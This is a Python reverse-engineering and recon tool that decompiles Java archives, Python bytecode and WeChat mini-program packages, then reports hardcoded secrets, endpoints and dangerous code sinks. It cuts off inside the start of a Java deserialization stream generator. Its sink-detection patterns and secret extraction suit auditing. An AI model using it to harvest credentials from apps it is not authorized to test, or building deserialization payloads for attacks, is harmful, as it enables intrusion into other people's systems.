#!/usr/bin/env python3
"""rev_tool v8（条32）：逆向/反编译工具集，与 attack.py 解耦。
子命令：dec_jar（jar/war 反编译+侦察）| dec_pyc | dec_wxapkg | deser_gen | dec_elf
质量原则：实战产出优先；入口收口（本文件 CLI 层），无散点防御。"""
import sys, os, re, json, math, zipfile, shutil, subprocess, tempfile, struct, base64

CFR = os.path.expanduser("~/lrn/ai/tools/cfr-0.152.jar")
RAG_SRC = os.path.expanduser("~/lrn/ai/rag_src")

# ── 侦察规则表（三类一表收敛）──────────────────────────────
KEY_HINT = re.compile(r'(?:api[_-]?key|apikey|secret|jwt|token|pass\w*|pwd|access[_-]?key|appkey|app[_-]?secret|credential|private[_-]?key)', re.I)
KEY_ASSIGN = re.compile(r'(?:static\s+)?(?:final\s+)?(?:String|char\[\])\s+(\w*(?:KEY|SECRET|TOKEN|PASS|CRED)\w*)\s*=\s*"([^"]{6,})"', re.I)
STR_CONST = re.compile(r'"([^"\n]{8,200})"')
KEY_PREFIX = ("sk-", "AK", "ghp_", "xoxb-", "AIza")
ENDPOINT_ANNO = re.compile(r'@(?:Request|Get|Post|Put|Delete|Patch)Mapping\((?:[^)]*?value\s*=\s*)?"([^"]+)"')
PATH_ANNO = re.compile(r'@Path\("([^"]+)"')
URLMAP_XML = re.compile(r'<url-pattern>([^<]+)</url-pattern>')
RPC_PATH = re.compile(r'"(/[A-Za-z0-9_/.{}$*-]{3,})"')
DANGER = [
    (r'Runtime\.getRuntime\(\)\.exec\(\s*"[^"]*"\s*\+', 'exec 拼接＝命令注入', 'High', 'CWE-78'),
    (r'Runtime\.getRuntime\(\)\.exec', 'Runtime.exec 命令执行面', 'High', 'CWE-78'),
    (r'new\s+ProcessBuilder', 'ProcessBuilder 命令执行面', 'High', 'CWE-78'),
    (r'new\s+ObjectInputStream', 'Java 反序列化入口', 'Critical', 'CWE-502'),
    (r'\.readObject\(\)', 'Java 反序列化消费', 'Critical', 'CWE-502'),
    (r'InitialContext[^;]*\.lookup|\.lookup\(\s*"\s*(?:rmi|ldap|dns)', 'JNDI lookup 注入面', 'Critical', 'CWE-74'),
    (r'SpelExpressionParser|\.parseExpression\(', 'SpEL 注入面', 'Critical', 'CWE-94'),
    (r'freemarker\.template\.Configuration|new\s+Template\(', 'Freemarker SSTI 面', 'Critical', 'CWE-1336'),
    (r'TemplateImpl|\.newTransformer\(', '模板字节码加载链', 'High', 'CWE-94'),
    (r'ScriptEngineManager|getEngineByName\(', '脚本引擎执行面', 'High', 'CWE-94'),
    (r'XMLDecoder', 'XMLDecoder RCE 面', 'Critical', 'CWE-91'),
    (r'\.loadClass\(|\.defineClass\(', '动态类加载面', 'High', 'CWE-470'),
    (r'getCipherSuite|TrustManager\(\)\s*\{|checkServerTrusted\(\s*\w+\s*,\s*\w+\s*\)\s*\{\s*\}', 'SSL 校验空实现', 'Medium', 'CWE-295'),
    (r'MessageDigest\.getInstance\(\s*"MD5"', 'MD5 弱哈希', 'Low', 'CWE-327'),
    (r' Cipher\.getInstance\(\s*"(?:DES|AES/ECB)', '弱加密模式', 'Medium', 'CWE-327'),
    (r'"(jdbc:[^"]{10,})"', 'JDBC 连接串（或含凭据）', 'Medium', 'CWE-798'),
    (r'executeQuery\(\s*"[^"]*"\s*\+|Statement[^;]{0,80}\+\s*\w+\s*\)', 'SQL 拼接', 'High', 'CWE-89'),
]
# 等级/CWE 编译期折进 tag 前缀（下游 recon/打印/rep 零改动，SARIF 出口解析此前缀）
DANGER_C = [(re.compile(p), f"[{sev}·{cwe}] {tag}") for p, tag, sev, cwe in DANGER]

def _entropy(s):
    if not s: return 0.0
    freq = {}
    for c in s: freq[c] = freq.get(c, 0) + 1
    return -sum((n / len(s)) * math.log2(n / len(s)) for n in freq.values())

def _looks_secret(name, val):
    if len(val) < 12: return False
    core = val.rstrip('=')  # 剥 base64 padding 尾再判形状
    # 值形状通用刀（named/entropy 共享，全对 core 判）
    if ' ' in core or '/' in core or '.' in core: return False  # 多词短语/包名类名/URI
    if re.fullmatch(r'[A-Za-z_]+', core): return False  # 标识符（SCREAMING_SNAKE/snake/驼峰_混合）
    if re.fullmatch(r'[A-Z][A-Z0-9_]*', core): return False  # SCREAMING_SNAKE 含数字变体（UTF16）
    if re.fullmatch(r'[A-Za-z0-9_]+', core) and core.count('_') >= 2 and re.search(r'[A-Z]{2,}', core): return False  # 混合大小写下划线常量名
    if re.fullmatch(r'[A-Za-z]+(?:-[A-Za-z]+)+', core): return False  # 全字母 kebab 词组
    if re.fullmatch(r'[A-Za-z0-9]+(?:-[A-Za-z0-9]+)+', core) and len(core.split('-')) >= 3 and all(len(p) <= 15 for p in core.split('-')): return False  # ≥3 短段 kebab 词组（jaxp12-schema-source-ns）
    if re.fullmatch(r'\d+', core): return False  # 纯数字串
    if re.search(r'[&?{}()#<>;,\'"`]', core) or '=' in core: return False  # URL 参数/模板/标点/内嵌 =
    if re.fullmatch(r'[A-Za-z0-9]+', core) and any(a in core.upper() for a in ('SHA', 'MD5', 'AES', 'RSA', 'HMAC', 'PBKDF', 'DES', 'CBC')): return False  # JCA 算法名
    if core.startswith('-') or core.endswith('-'): return False  # 前后缀拼接残片
    if re.fullmatch(r'[A-Z][A-Za-z0-9]*(?:-[A-Z][A-Za-z0-9]*)+', core): return False  # HTTP header 名
    if any(k in core for k in ('.*', '(?', '[', '\\', '%')): return False  # 正则/格式串
    if any(k in core for k in ('ABCDEFGHIJ', 'abcdefghij', '0123456789')): return False  # 顺序字母表
    if name and name.lower() == val.lower(): return False  # 名=值自引用默认
    # 命中路
    if name and KEY_HINT.search(name): return True
    if core.startswith(KEY_PREFIX): return True
    # 熵/形状路
    if re.fullmatch(r'[A-Za-z0-9+/=_-]{16,}', val) and _entropy(core) > 3.8: return True
    if re.fullmatch(r'[0-9a-fA-F]{24,}', core): return True
    if (re.search(r'[A-Z]', val) and re.search(r'[a-z]', val)
            and re.search(r'[\d]', val) and re.search(r'[@#!$%^&*~]', val)
            and not val.startswith(("http", "/"))): return True  # 密码形状（四类字符齐备）
    return False

def _dedup_entropy(S):
    """同值 entropy 命中 ≥3 次 = 常量复用（配置/字母表），弃"""
    from collections import Counter
    cnt = Counter(v for _, _, k, v in S if k == "entropy")
    return [x for x in S if x[2] != "entropy" or cnt[x[3]] < 3]

# ── SARIF 2.1.0 出口（等级/CWE 从 tag 内嵌前缀解析，格式由本工具表约定）──
SEV_LV = {"Critical": "error", "High": "error", "Medium": "warning", "Low": "note"}
_TAG_META = re.compile(r'\[(Critical|High|Medium|Low)·(CWE-\d+)\]\s*(.*)')

def _sarif_write(out, results):
    """results: [(rule, tag, msg, uri, line)]；GitHub code scanning / CI 卡门可直接消费"""
    sarif = {"$schema": "https://json.schemastore.org/sarif-2.1.0.json", "version": "2.1.0",
             "runs": [{"tool": {"driver": {"name": "rev_tool",
                     "rules": [{"id": r} for r in sorted({x[0] for x in results})]}},
                       "results": []}]}
    for rule, tag, msg, uri, line in results:
        m = _TAG_META.match(tag)
        sev = m.group(1) if m else "Low"
        sarif["runs"][0]["results"].append({
            "ruleId": rule, "level": SEV_LV[sev],
            "message": {"text": f"{tag}  {msg}"[:500]},
            "locations": [{"physicalLocation": {"artifactLocation": {"uri": uri},
                                                "region": {"startLine": line or 1}}}],
            "properties": {"severity": sev, "cwe": m.group(2) if m else ""}})
    json.dump(sarif, open(out, "w", encoding="utf-8"), ensure_ascii=False, indent=1)

# ── 轻量污点（条 32.4）：source 变量收集 → sink 同行引用即实锤，sev 至少 High ──
TAINT_SRC_J = re.compile(r'(\w+)\s*=\s*\w+\.(?:getParameter|getHeader|getQueryString|getCookies?|getInputStream)\(')
TAINT_SRC_P = re.compile(r'(\w+)\s*=\s*(?:request\.(?:args|form|json|values|cookies|data)[.\w]*\.(?:get\()?\(?|input\(|sys\.argv)')
def _taint_up(tag, mark="〔污点实锤〕", floor=True):
    m = _TAG_META.match(tag)
    if not m: return tag + mark
    sev = m.group(1) if not floor or m.group(1) in ("Critical", "High") else "High"
    return f"[{sev}·{m.group(2)}] {m.group(3)}{mark}"

def _sarif_secrets(rs, S):
    """secrets 统一挂 CWE-798·High（named 与 entropy 同档）"""
    seen = set()
    rs.extend(("[High·CWE-798] 硬编码密钥", "[High·CWE-798] 硬编码密钥",
               f"{k} = {v[:60]}" if k != "entropy" else v[:60], p, i)
              for p, i, k, v in sorted(set(S), key=lambda x: x[2] == "entropy")
              if not (v in seen or seen.add(v)))
    return rs

def recon_java(text, path):
    """单文件侦察：返回 (secrets, endpoints, dangers) 列表（含行号）"""
    lines = text.splitlines()
    secrets, endpoints, dangers = [], [], []
    hit_lines = set()
    for i, ln in enumerate(lines, 1):
        for m in KEY_ASSIGN.finditer(ln):
            if _looks_secret(m.group(1), m.group(2)):
                secrets.append((path, i, m.group(1), m.group(2)))
                hit_lines.add(i)
        for m in ENDPOINT_ANNO.finditer(ln):
            endpoints.append((path, i, "anno", m.group(1)))
        for m in PATH_ANNO.finditer(ln):
            endpoints.append((path, i, "jaxrs", m.group(1)))
        for m in URLMAP_XML.finditer(ln):
            endpoints.append((path, i, "web.xml", m.group(1)))
    tainted = {m.group(1) for l in lines for m in TAINT_SRC_J.finditer(l)}
    for i, ln in enumerate(lines, 1):
        for rx, tag in DANGER_C:
            if rx.search(ln):
                if any(v and re.search(rf'\b{v}\b', ln) for v in tainted):
                    tag = _taint_up(tag)
                dangers.append((path, i, tag, ln.strip()[:120]))
    # 高熵字符串常量兜底扫（全文本级别）
    for m in STR_CONST.finditer(text):
        v = m.group(1)
        ln = text[:m.start()].count("\n") + 1
        if ln in hit_lines: continue
        if _looks_secret(None, v) and not v.startswith(("http://", "https://", "jdbc:", "/")):
            secrets.append((path, ln, "entropy", v))
    return secrets, endpoints, dangers

# ── dec_jar ────────────────────────────────────────────────
def _unpack_jars(root, depth=0, seen=None):
    """递归解包目录内全部嵌套 jar/war（限深 3）"""
    seen = seen if seen is not None else set()
    if depth > 3: return
    for dirpath, _, files in os.walk(root):
        for f in files:
            if not (f.endswith(".jar") or f.endswith(".war")): continue
            p = os.path.join(dirpath, f)
            k = os.path.getsize(p)
            if (p, k) in seen: continue
            seen.add((p, k))
            dest = os.path.join(dirpath, "__unpacked__", f"{f}.{k:x}")
            os.makedirs(dest, exist_ok=True)
            try:
                with zipfile.ZipFile(p) as z: z.extractall(dest)
            except zipfile.BadZipFile:
                continue
            _unpack_jars(dest, depth + 1, seen)

def dec_jar(args):
    """用法：rev_tool.py dec_jar <jar|war|dir> [--rag]"""
    target, rag = args[0], "--rag" in args
    if not os.path.exists(target):
        sys.exit(f"[!] 目标不存在: {target}")
    work = tempfile.mkdtemp(prefix="decjar_")
    srcdir = os.path.join(work, "src"); os.makedirs(srcdir)
    if os.path.isfile(target) and (target.endswith((".jar", ".war"))):
        with zipfile.ZipFile(target) as z: z.extractall(srcdir)
    elif os.path.isdir(target):
        shutil.copytree(target, srcdir, dirs_exist_ok=True)
    else:
        shutil.copy(target, srcdir)
    _unpack_jars(srcdir)
    alljar = os.path.join(work, "all_classes.jar")
    with zipfile.ZipFile(alljar, "w", zipfile.ZIP_DEFLATED) as z:
        for dp, _, fs in os.walk(srcdir):
            for f in fs:
                if f.endswith((".class", ".jar", ".war")):
                    p = os.path.join(dp, f)
                    z.write(p, os.path.relpath(p, srcdir))
    outdir = os.path.join(work, "java")
    r = subprocess.run(["java", "-jar", CFR, alljar, "--outputdir", outdir, "--silent", "true"],
                       capture_output=True, text=True, timeout=1800)
    jfiles = []
    for dp, _, fs in os.walk(outdir):
        jfiles += [os.path.join(dp, f) for f in fs if f.endswith(".java")]
    if not jfiles:
        sys.exit(f"[!] CFR 零产出（stderr 尾: {r.stderr[-300:] if r.stderr else '无'}）")
    S, E, D = [], [], []
    for jf in jfiles:
        rel = os.path.relpath(jf, outdir)
        try: text = open(jf, encoding="utf-8", errors="replace").read()
        except OSError: continue
        s, e, d = recon_java(text, rel)
        S += s; E += e; D += d
    name = os.path.splitext(os.path.basename(target))[0] if os.path.isfile(target) else os.path.basename(target.rstrip("/"))
    print(f"══ dec_jar 报告: {name} ══")
    print(f"  反编译 {len(jfiles)} 个 .java")
    print(f"\n[密钥/凭据] {len(S)} 处")
    for p, i, k, v in sorted(set(S))[:60]:
        print(f"  {p}:{i}  {k} = {v[:70]}")
    print(f"\n[端点/路由] {len(set(E))} 处")
    for p, i, src, v in sorted(set(E), key=lambda x: x[3])[:80]:
        print(f"  {p}:{i}  ({src}) {v}")
    print(f"\n[危险面] {len(set(D))} 处")
    for p, i, tag, ln in sorted(set(D))[:80]:
        print(f"  {p}:{i}  [{tag}]  {ln[:90]}")
    rep = {"target": name, "java_files": len(jfiles),
           "secrets": sorted(set(S)), "endpoints": sorted(set(E)), "dangers": sorted(set(D))}
    repfile = f"/tmp/decjar_{name}.json"
    json.dump(rep, open(repfile, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print(f"\n[+] 报告落盘 {repfile}；反编译源码 {outdir}")
    if "--sarif" in args:
        rs = [(t, t, ln[:200], p, i) for p, i, t, ln in set(D)]
        _sarif_secrets(rs, S)
        _sarif_write(f"/tmp/decjar_{name}.sarif", rs)
        print(f"[+] SARIF 落盘 /tmp/decjar_{name}.sarif（{len(rs)} 条）")
    if rag:
        ragdir = os.path.join(RAG_SRC, "dec_jar", name)
        shutil.rmtree(ragdir, ignore_errors=True)
        shutil.copytree(outdir, ragdir)
        print(f"[+] RAG 出口：{ragdir}（下次 rag build 收录）")
    return rep

# ── dec_pyc（三级梯：pycdc 源码级 → 本机 marshal+dis → pycdas 文本）──
PYCDC = os.path.expanduser("~/lrn/ai/tools/pycdc/pycdc")
PYCDAS = os.path.expanduser("~/lrn/ai/tools/pycdc/pycdas")

PY_DANGER = [
    (r'\beval\(', 'eval 动态执行', 'Critical', 'CWE-94'),
    (r'\bexec\(', 'exec 动态执行', 'Critical', 'CWE-94'),
    (r'pickle\.loads?\(|from cPickle', 'pickle 反序列化', 'Critical', 'CWE-502'),
    (r'os\.popen\(|os\.system\(', 'os 命令执行', 'High', 'CWE-78'),
    (r'subprocess\.\w+\([^)]*shell\s*=\s*True', 'subprocess shell=True', 'High', 'CWE-78'),
    (r'marshal\.loads\(', 'marshal 反序列化', 'Critical', 'CWE-502'),
    (r'__import__\(', '动态导入', 'Medium', 'CWE-94'),
    (r'\.execute\(\s*["\'](?:SELECT|INSERT|UPDATE|DELETE|select|insert|update|delete)[^"\']*["\']\s*\+', 'SQL 拼接', 'High', 'CWE-89'),
    (r'\.execute\(\s*f["\']', 'SQL f-string 拼接', 'High', 'CWE-89'),
    (r'debug\s*=\s*True', 'Flask debug 开启', 'Low', 'CWE-489'),
    (r'yaml\.load\(\s*(?!\w+Loader)', 'yaml 不安全加载', 'High', 'CWE-502'),
    (r'\bctypes\.\w+\(', 'ctypes 原生调用', 'Medium', 'CWE-78'),
    (r'compile\(\s*\w+\s*,\s*.+\+.+\)', '动态编译拼接源', 'High', 'CWE-94'),
]
PY_DANGER_C = [(re.compile(p), f"[{sev}·{cwe}] {tag}") for p, tag, sev, cwe in PY_DANGER]
PY_KEY_ASSIGN = re.compile(r'^(\w*(?:API|KEY|SECRET|TOKEN|PASS|CRED|SALT|SIGN)\w*)\s*=\s*["\']([^"\']{6,})["\']', re.M)
PY_STR_CONST = re.compile(r'["\']([^"\'\n]{8,200})["\']')
PY_ENDPOINT_ANNO = re.compile(r'@(?:\w+)\.(?:route|get|post|put|delete|patch)\(\s*"([^"]+)"')
PY_PATH_CONST = re.compile(r'^["\']?(/[A-Za-z0-9_/<>{}$*,.-]{3,})["\']?$', re.M)
NAME_DANGER = {"popen": "[High·CWE-78] popen 命令执行面", "system": "[High·CWE-78] system 命令执行面",
               "eval": "[Critical·CWE-94] eval 动态执行", "exec": "[Critical·CWE-94] exec 动态执行",
               "__import__": "[Medium·CWE-94] 动态导入", "Popen": "[High·CWE-78] subprocess.Popen",
               "loads": "[Critical·CWE-502] 反序列化 loads 面", "LoadClass": "[High·CWE-470] 动态类加载",
               "Lookup": "[Critical·CWE-74] JNDI/反射 lookup 面", "defineClass": "[High·CWE-470] 动态类加载",
               "execute": "[High·CWE-89] execute 调用（复核 SQL 拼接）",
               "debug": "[Low·CWE-489] debug 参数面（复核 debug=True）",
               "shell": "[High·CWE-78] shell= 参数（subprocess shell=True 面）"}

def recon_py(text, path):
    lines = text.splitlines()
    secrets, endpoints, dangers = [], [], []
    hit_lines = set()
    for i, ln in enumerate(lines, 1):
        for m in PY_KEY_ASSIGN.finditer(ln):
            if _looks_secret(m.group(1), m.group(2)):
                secrets.append((path, i, m.group(1), m.group(2)))
                hit_lines.add(i)
        for m in PY_ENDPOINT_ANNO.finditer(ln):
            endpoints.append((path, i, "route", m.group(1)))
    tainted = {m.group(1) for l in lines for m in TAINT_SRC_P.finditer(l)}
    for i, ln in enumerate(lines, 1):
        for rx, tag in PY_DANGER_C:
            if rx.search(ln):
                if any(v and re.search(rf'\b{v}\b', ln) for v in tainted):
                    tag = _taint_up(tag)
                dangers.append((path, i, tag, ln.strip()[:120]))
    for m in PY_STR_CONST.finditer(text):
        v = m.group(1)
        ln = text[:m.start()].count("\n") + 1
        if ln in hit_lines: continue
        if _looks_secret(None, v) and not v.startswith(("http://", "https://", "jdbc:", "/")):
            secrets.append((path, ln, "entropy", v))
    for m in PY_PATH_CONST.finditer(text):
        if m.group(1).count("/") >= 1 and not m.group(1).endswith(("/", ".js", ".css")):
            endpoints.append((path, text[:m.start()].count("\n") + 1, "const", m.group(1)))
    return secrets, endpoints, dangers

def _marshal_recon(pyc_path):
    """本机同版本 pyc：marshal 直读 code object，常量/名字/dis 三路侦察"""
    import marshal, dis, io as _io
    data = open(pyc_path, "rb").read()
    code = marshal.loads(data[16:])
    strs, names = [], []
    def walk(co):
        names.extend(co.co_names)
        for c in co.co_consts:
            if isinstance(c, str): strs.append((c, co.co_name))
            elif isinstance(c, tuple):
                strs.extend((x, co.co_name) for x in c if isinstance(x, str))
            elif hasattr(c, "co_name"): walk(c)
    walk(code)
    buf = _io.StringIO()
    dis.dis(code, file=buf, depth=None)
    return strs, sorted(set(names)), buf.getvalue()

def dec_pyc(args):
    """用法：rev_tool.py dec_pyc <.pyc|目录> [--rag]"""
    import importlib.util
    target, rag = args[0], "--rag" in args
    if not os.path.exists(target):
        sys.exit(f"[!] 目标不存在: {target}")
    pycs = []
    if os.path.isfile(target): pycs = [target]
    else:
        for dp, _, fs in os.walk(target):
            pycs += [os.path.join(dp, f) for f in fs if f.endswith(".pyc")]
    if not pycs:
        sys.exit("[!] 未发现 .pyc")
    mymagic = importlib.util.MAGIC_NUMBER
    S, E, D, texts = [], [], [], {}
    for p in pycs:
        rel = os.path.relpath(p, os.path.dirname(os.path.abspath(target)))
        raw = open(p, "rb").read()
        src, how = None, None
        r = subprocess.run([PYCDC, p], capture_output=True, text=True, timeout=120)
        if r.returncode == 0 and r.stdout.strip() and "Bad MAGIC" not in r.stderr:
            src, how = r.stdout, "pycdc 源码级"
        if src is None and raw[:4] == mymagic:
            strs, names, distext = _marshal_recon(p)
            if {"input", "request", "argv"} & set(names):   # 模块级 source/sink 函数同现（粗粒度，sev 不升）
                for n in names:
                    if n in NAME_DANGER:
                        D.append((rel, 0, _taint_up(NAME_DANGER[n], "〔污点同现〕", False), f"co_names 含 {n}"))
            else:
                for n in names:
                    if n in NAME_DANGER:
                        D.append((rel, 0, NAME_DANGER[n], f"co_names 含 {n}"))
            src = distext + "\n" + "\n".join(repr(s) for s, fn in strs)
            how = "marshal+dis（本机同版本）"
        if src is None:
            r2 = subprocess.run([PYCDAS, "-d", "-p", p], capture_output=True, text=True, timeout=120)
            src, how = r2.stdout or r2.stderr, "pycdas 反汇编兜底"
        texts[rel] = src
        s, e, d = recon_py(src, f"{rel}({how})")
        S += s; E += e; D += d
    S = _dedup_entropy(S)
    name = os.path.splitext(os.path.basename(target))[0] if os.path.isfile(target) else os.path.basename(os.path.abspath(target).rstrip("/"))
    print(f"══ dec_pyc 报告: {name} ══")
    print(f"  pyc {len(pycs)} 个")
    print(f"\n[密钥/凭据] {len(set(S))} 处（named 优先）")
    for p, i, k, v in sorted(set(S), key=lambda x: x[2] == "entropy")[:60]:
        print(f"  {p}:{i}  {k} = {v[:70]}")
    print(f"\n[端点/路由] {len(set(E))} 处")
    for p, i, src, v in sorted(set(E), key=lambda x: x[3])[:80]:
        print(f"  {p}:{i}  ({src}) {v}")
    print(f"\n[危险面] {len(set(D))} 处")
    for p, i, tag, ln in sorted(set(D))[:80]:
        print(f"  {p}:{i}  [{tag}]  {ln[:90]}")
    rep = {"target": name, "pyc_files": len(pycs),
           "secrets": sorted(set(S)), "endpoints": sorted(set(E)), "dangers": sorted(set(D))}
    repfile = f"/tmp/decpyc_{name}.json"
    json.dump(rep, open(repfile, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print(f"\n[+] 报告落盘 {repfile}")
    if "--sarif" in args:
        rs = [(t, t, ln[:200], p, i) for p, i, t, ln in set(D)]
        _sarif_secrets(rs, S)
        _sarif_write(f"/tmp/decpyc_{name}.sarif", rs)
        print(f"[+] SARIF 落盘 /tmp/decpyc_{name}.sarif（{len(rs)} 条）")
    if rag:
        ragdir = os.path.join(RAG_SRC, "dec_pyc", name)
        shutil.rmtree(ragdir, ignore_errors=True)
        os.makedirs(ragdir, exist_ok=True)
        for rel, src in texts.items():
            outp = os.path.join(ragdir, rel.replace("/", "__") + ".txt")
            os.makedirs(os.path.dirname(outp), exist_ok=True)
            open(outp, "w", encoding="utf-8").write(src)
        print(f"[+] RAG 出口：{ragdir}（下次 rag build 收录）")
    return rep

# ── dec_wxapkg（小程序包解包+js 反混淆+侦察）─────────────────
WX_URL = re.compile(r'https?://[A-Za-z0-9.-]+(?::\d+)?(?:/[^\s"\'<>{}(),\\]*)?')
WX_KEY_ASSIGN = re.compile(r'(\w*(?:api[_]?key|apikey|secret|token|appid|app[_]?secret|key)\w*)\s*[:=]\s*["\']([^"\']{6,})["\']', re.I)
WX_SIGN_HINT = re.compile(r'function\s+(\w*(?:sign|encrypt|decrypt|hmac|digest)\w*)\s*\(', re.I)
WX_PAGES = re.compile(r'"pages"\s*:\s*\[([^\]]*)\]')
ARR_DEF = re.compile(r'(?:var|let|const)\s+(\w{1,8})\s*=\s*(\[(?:(?:"(?:[^"\\]|\\.)*"|\'(?:[^\'\\]|\\.)*\')\s*,?\s*)+\])\s*;')

def _unescape_js(s):
    s = re.sub(r'\\x([0-9a-fA-F]{2})', lambda m: chr(int(m.group(1), 16)), s)
    return re.sub(r'\\u([0-9a-fA-F]{4})', lambda m: chr(int(m.group(1), 16)), s)

def _fold_strarr(src):
    """字符串数组折叠：var _0x=[..]; 后文 _0x[N] 引用替换回明文"""
    import ast
    for m in list(ARR_DEF.finditer(src)):
        name, arr = m.group(1), m.group(2)
        try:
            items = ast.literal_eval(arr)
        except (ValueError, SyntaxError):
            continue
        if not (isinstance(items, list) and items and all(isinstance(x, str) for x in items)):
            continue
        if len(re.findall(re.escape(name) + r'\[\d+\]', src)) < 2:
            continue
        def rep(rm, items=items):
            i = int(rm.group(1))
            return json.dumps(items[i]) if i < len(items) else rm.group(0)
        src = re.sub(re.escape(name) + r'\[(\d+)\]', rep, src)
    return src

def _rename_obf(src):
    """_0x 十六进制名 → 语义名（首个通常是字符串表）"""
    names = []
    for m in re.finditer(r'_0x[0-9a-zA-Z]{1,8}\b', src):
        if m.group(0) not in names: names.append(m.group(0))
    for i, n in enumerate(names):
        src = re.sub(re.escape(n) + r'\b', 'strTable' if i == 0 else f'v{i}', src)
    return src

def _beautify_js(src):
    """字符串感知的换行缩进 beautifier"""
    out, ind, i, n = [], 0, 0, len(src)
    q = None
    while i < n:
        c = src[i]
        if q:
            out.append(c)
            if c == '\\' and i + 1 < n: out.append(src[i+1]); i += 2; continue
            if c == q: q = None
            i += 1; continue
        if c in '"\'':
            q = c; out.append(c); i += 1; continue
        if c == '{': ind += 1; out.append(c + '\n' + '  ' * ind); i += 1; continue
        if c == '}':
            ind = max(0, ind - 1); out.append('\n' + '  ' * ind + c); i += 1; continue
        if c == ';': out.append(c + '\n' + '  ' * ind); i += 1; continue
        if c == '\n': out.append('\n' + '  ' * ind); i += 1; continue
        out.append(c); i += 1
    return ''.join(out)

def _extract_fn(src, fname):
    """提取函数体（配对大括号，字符串感知）"""
    m = re.search(r'function\s+' + re.escape(fname) + r'\s*\([^)]*\)\s*\{', src)
    if not m: return None
    i, depth, q = m.end() - 1, 0, None
    while i < len(src):
        c = src[i]
        if q:
            if c == '\\': i += 2; continue
            if c == q: q = None
        elif c in '"\'': q = c
        elif c == '{': depth += 1
        elif c == '}':
            depth -= 1
            if depth == 0: return src[m.start():i+1]
        i += 1
    return src[m.start():]

def _parse_wxapkg(blob):
    """头 0xBE + info1(4) + idxLen(4) + bodyLen(4) + 0xED；索引项：名长/名/偏移/大小"""
    if blob[0] != 0xBE or blob[13] != 0xED:
        sys.exit(f"[!] 非 wxapkg 格式（头 {blob[0]:#x}/{blob[13]:#x}，需 0xBE/0xED）")
    idx_len = int.from_bytes(blob[5:9], "big")
    pos = 18  # 14 头 + 4 fileCount
    nfiles = int.from_bytes(blob[14:18], "big")
    entries = []
    for _ in range(nfiles):
        nl = int.from_bytes(blob[pos:pos+4], "big"); pos += 4
        name = blob[pos:pos+nl].decode("utf-8", "replace"); pos += nl
        off = int.from_bytes(blob[pos:pos+4], "big"); pos += 4
        sz = int.from_bytes(blob[pos:pos+4], "big"); pos += 4
        entries.append((name, off, sz))
    body = blob[14 + idx_len:]
    return [(nm, body[off:off+sz]) for nm, off, sz in entries]

def dec_wxapkg(args):
    """用法：rev_tool.py dec_wxapkg <pkg.wxapkg> [--rag]"""
    target, rag = args[0], "--rag" in args
    if not os.path.exists(target):
        sys.exit(f"[!] 目标不存在: {target}")
    blob = open(target, "rb").read()
    files = _parse_wxapkg(blob)
    name = os.path.splitext(os.path.basename(target))[0]
    outdir = f"/tmp/decwx_{name}"
    shutil.rmtree(outdir, ignore_errors=True)
    S, U, SIG, PAGES, texts = [], [], [], [], {}
    for fn, data in files:
        text = data.decode("utf-8", "replace")
        if fn.endswith(".js"):
            text = _beautify_js(_rename_obf(_fold_strarr(_unescape_js(text))))
        texts[fn] = text
        op = os.path.join(outdir, fn)
        os.makedirs(os.path.dirname(op), exist_ok=True)
        open(op, "w", encoding="utf-8").write(text)
        if fn.endswith(".json"):
            for pm in WX_PAGES.finditer(text):
                PAGES += re.findall(r'"([^"]+)"', pm.group(1))
        for m in WX_URL.finditer(text):
            U.append((fn, m.group(0)))
        hit_lines = set()
        for m in WX_KEY_ASSIGN.finditer(text):
            if _looks_secret(m.group(1), m.group(2)):
                S.append((fn, text[:m.start()].count("\n") + 1, m.group(1), m.group(2)))
                hit_lines.add(text[:m.start()].count("\n") + 1)
        for m in PY_STR_CONST.finditer(text):
            v = m.group(1)
            ln = text[:m.start()].count("\n") + 1
            if ln in hit_lines: continue
            if _looks_secret(None, v) and not v.startswith(("http", "/")):
                S.append((fn, ln, "entropy", v))
        for m in WX_SIGN_HINT.finditer(text):
            body = _extract_fn(text, m.group(1))
            if body: SIG.append((fn, m.group(1), body[:400]))
    S = _dedup_entropy(S)
    print(f"══ dec_wxapkg 报告: {name} ══")
    print(f"  解包 {len(files)} 个文件（{', '.join(sorted(set(f.split('.')[-1] for f, _ in files)))}）")
    print(f"\n[API 域名/端点] {len(set(U))} 处")
    for fn, u in sorted(set(U))[:60]:
        print(f"  {fn}  {u}")
    print(f"\n[密钥/凭据] {len(set(S))} 处（named 优先）")
    for p, i, k, v in sorted(set(S), key=lambda x: x[2] == "entropy")[:60]:
        print(f"  {p}:{i}  {k} = {v[:70]}")
    print(f"\n[签名/加密函数] {len(SIG)} 处")
    for fn, fname, body in SIG[:10]:
        print(f"  {fn}  {fname}():\n    " + body.replace("\n", "\n    ")[:500])
    print(f"\n[页面路由] {len(PAGES)} 个")
    for p in PAGES[:40]:
        print(f"  {p}")
    rep = {"target": name, "files": [f for f, _ in files],
           "urls": sorted(set(U)), "secrets": sorted(set(S), key=lambda x: x[2] == "entropy"),
           "sign_fns": SIG, "pages": PAGES}
    repfile = f"/tmp/decwx_{name}.json"
    json.dump(rep, open(repfile, "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print(f"\n[+] 解包产物 {outdir}；报告 {repfile}")
    if rag:
        ragdir = os.path.join(RAG_SRC, "dec_wxapkg", name)
        shutil.rmtree(ragdir, ignore_errors=True)
        shutil.copytree(outdir, ragdir)
        print(f"[+] RAG 出口：{ragdir}（下次 rag build 收录）")
    return rep

# ── P3 deser_gen：纯 Python Java 序列化流写引擎（handle 跟踪，可产引用去重流）──────
# handle 序（JDK 实测）：classdesc 先于其字段内类型串分配；对象 handle 后于其 desc。
# 参考：本机 JDK 生成的 URLDNS 流 267B，urldns 子命令可字节级复刻。

class _SerW:
    NULL, REF, DESC, OBJ = 0x70, 0x71, 0x72, 0x73
    STR, BLOCK, ENDBLOCK = 0x74, 0x77, 0x78
    def __init__(self):
        self.b = bytearray(b"\xac\xed\x00\x05")
        self.h, self.n, self.written = {}, 0x7E0000, set()
    def handle(self, key):
        if key not in self.h:
            self.h[key] = self.n; self.n += 1
        return self.h[key]
    def u1(self, v): self.b.append(v & 0xFF)
    def u2(self, v): self.b += v.to_bytes(2, "big")
    def u4(self, v): self.b += v.to_bytes(4, "big", signed=True)
    def u8(self, v): self.b += (v & 0xFFFFFFFFFFFFFFFF).to_bytes(8, "big")
    def utf(self, s):
        e = s.encode("utf-8"); self.u2(len(e)); self.b += e
    def string(self, s):
        """TC_STRING 全量 + 登记 handle"""
